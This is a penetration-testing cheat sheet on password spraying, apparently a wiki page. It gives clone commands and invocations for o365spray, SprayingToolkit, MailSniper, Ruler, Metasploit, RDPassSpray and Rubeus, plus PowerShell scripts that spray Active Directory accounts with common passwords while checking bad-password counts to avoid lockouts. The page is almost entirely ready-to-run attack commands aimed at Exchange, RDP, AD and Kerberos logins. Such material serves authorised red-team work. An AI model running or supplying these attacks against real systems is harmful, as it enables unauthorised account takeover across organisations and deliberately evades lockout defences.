# Password spraying

# - [Exchange password spraying](#Passwordspraying-Exchangepasswordspraying) - [o365spray](#Passwordspraying-o365spray) - [SprayingToolkit](#Passwordspraying-SprayingToolkit) - [Mailsniper](#Passwordspraying-Mailsniper) - [Ruler](#Passwordspraying-Ruler) - [Metasploit](#Passwordspraying-Metasploit) - [RDP password spraying](#Passwordspraying-RDPpasswordspraying) - [Active Directory password spraying](#Passwordspraying-ActiveDirectorypasswordspraying) - [Invoke-DomainSpray](#Passwordspraying-Invoke-DomainSpray) - [Spraying with dsacls](#Passwordspraying-Sprayingwithdsacls) - [Spraying with Start-Process](#Passwordspraying-SprayingwithStart-Process) - [Kerberos password spraying](#Passwordspraying-Kerberospasswordspraying)

Need a custom password list that includes things like variations of the target's organisation name? Check out [Pagen (PAssword GENerator)](/pages/viewpage.action?pageId=272924828)

# Exchange password spraying

### o365spray

```
git clone https://github.com/0xZDH/o365spray


# Validate if the domain is using O365
python3 o365spray.py --validate --domain acme.com.au

# Spray a potentially valid list of users
sudo python3 o365spray.py --enum -U ~/ACME/ACME_Users.txt --domain acme.com.au

# Spray a valid list of users
sudo python3 o365spray.py --spray -U /opt/o365spray/enum/enum_valid_accounts.2210192315.txt -p spring2022 -c 2 --lockout 5 --domain acme.com.au
```

### SprayingToolkit

```
git clone https://github.com/byt3bl33d3r/SprayingToolkit
sudo -H pip3 install -r requirements.txt


./atomizer.py owa contoso.com 'Fall2018' emails.txt 
./atomizer.py lync contoso.com 'Fall2018' emails.txt 
./atomizer lync contoso.com --csvfile accounts.csv 
./atomizer lync contoso.com --user-as-pass usernames.txt 
./atomizer owa 'https://owa.contoso.com/autodiscover/autodiscover.xml' --recon 
./atomizer.py owa contoso.com passwords.txt emails.txt -i 0:45:00 --gchat <GCHAT_WEBHOOK_URL> 
./atomizer.py owa zeropointsecurity.co.uk May2019 userlist.txt
```

### Mailsniper

```
git clone https://github.com/dafthack/MailSniper

Invoke-PasswordSprayOWA -ExchHostname mail.zeropointsecurity.local -UserList .\users.txt -Password Password123 
Invoke-PasswordSprayEAS -ExchHostname mail.zeropointsecurity.local -UserList .\users.txt -Password Password123 
Invoke-PasswordSprayEWS -ExchHostname mail.zeropointsecurity.local -UserList .\users.txt -Password Password123
```

### Ruler

```
git clone https://github.com/sensepost/ruler/releases

./ruler --url http://autodiscover.somedomain.com/autodiscover/autodiscover.xml 
./ruler --domain targetdomain.com brute --users /path/to/user.txt --passwords /path/to/passwords.txt 
./ruler --domain evilcorp.ninja --insecure brute --userpass userpass.txt -v # --insecure //if the Exchange server has a bad SSL cerificate
```

### Metasploit

```
# OWA
msf > use auxiliary/scanner/http/owa_login
msf auxiliary(owa_login) > show actions
    ...actions...
msf auxiliary(owa_login) > set ACTION < action-name >
msf auxiliary(owa_login) > show options
    ...show and set options...
msf auxiliary(owa_login) > run

# EWS
msf > use auxiliary/scanner/http/owa_ews_login
msf auxiliary(owa_ews_login) > show actions
    ...actions...
msf auxiliary(owa_ews_login) > set ACTION < action-name >
msf auxiliary(owa_ews_login) > show options
    ...show and set options...
msf auxiliary(owa_ews_login) > run
```

# RDP password spraying

```
git clone https://github.com/xFreed0m/RDPassSpray

python3 RDPassSpray.py -u victim -p Summer2020! -d computername -t 10.100.10.240:65520
```

# Active Directory password spraying

<https://raw.githubusercontent.com/ZilentJack/Spray-Passwords/master/Spray-Passwords.ps1>

### Invoke-DomainSpray

```
Get-ADUser -Properties name -Filter * | Select-Object -ExpandProperty name |  Out-File users.txt
type users.txt
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

### Spraying with dsacls

```
$domain = ((cmd /c set u)[-3] -split "=")[-1]
$pdc = ((nltest.exe /dcname:$domain) -split "\\\\")[1]
$lockoutBadPwdCount = ((net accounts /domain)[7] -split ":" -replace " ","")[1]
$password = "123456"

# (Get-Content users.txt)
"krbtgt","spotless" | % {
    $badPwdCount = Get-ADObject -SearchBase "cn=$_,cn=users,dc=$domain,dc=local" -Filter * -Properties badpwdcount -Server $pdc | Select-Object -ExpandProperty badpwdcount
    if ($badPwdCount -lt $lockoutBadPwdCount - 3) {
        $isInvalid = dsacls.exe "cn=domain admins,cn=users,dc=offense,dc=local" /user:$_@offense.local /passwd:$password | select-string -pattern "Invalid Credentials"
        if ($isInvalid -match "Invalid") {
            Write-Host "[-] Invalid Credentials for $_ : $password" -foreground red
        } else {
            Write-Host "[+] Working Credentials for $_ : $password" -foreground green
        }        
    }
}
```

### Spraying with Start-Process

This will spray only users that currently have 0 bad password attempts and has the dependency of powerview

```
function Get-BadPasswordCount {
    param(
        $username = "username",
        $domain = "offense.local"
    )
    $pdc = (get-netdomain -domain $domain).PdcRoleOwner
    $badPwdCount = (Get-NetUser $username -Domain $domain -DomainController $pdc.name).badpwdcount
    return $badPwdCount
}

$users = Get-netuser -properties samaccountname | Select-Object -ExpandProperty samaccountname
$domain = "offense.local"
$password = "123456"

Write-Host $users.Count users supplied; $users | % {
    $badPasswordCount = Get-BadPasswordCount -username $_ -Domain $domain
    if ($badPasswordCount -lt 0) {
        Write-Host Spraying : -NoNewline; Write-host -ForegroundColor Green " $_"
        $credentials = New-Object System.Management.Automation.PSCredential -ArgumentList @("$domain\$_",(ConvertTo-SecureString -String $password -AsPlainText -Force))
        Start-Process cmd -Credential ($credentials)
    } else {
        Write-Host "Ignoring $_ with $badPasswordCount badPwdCount" -ForegroundColor Red
    }
}
```

# Kerberos password spraying

1. Rubeus.exe /users:USERS\_FILE /passwords:PASSWORDS\_FILE /domain:DOMAIN /outfile:OUTPUT\_FILE
2. <https://gist.githubusercontent.com/ropnop/c53bb27678b68435c5537057c585736c/raw/25f11866d981d0c6667d3c59ece2817ff5663fb8/kinit_user_brute.sh>
3. Kerbrute from Linux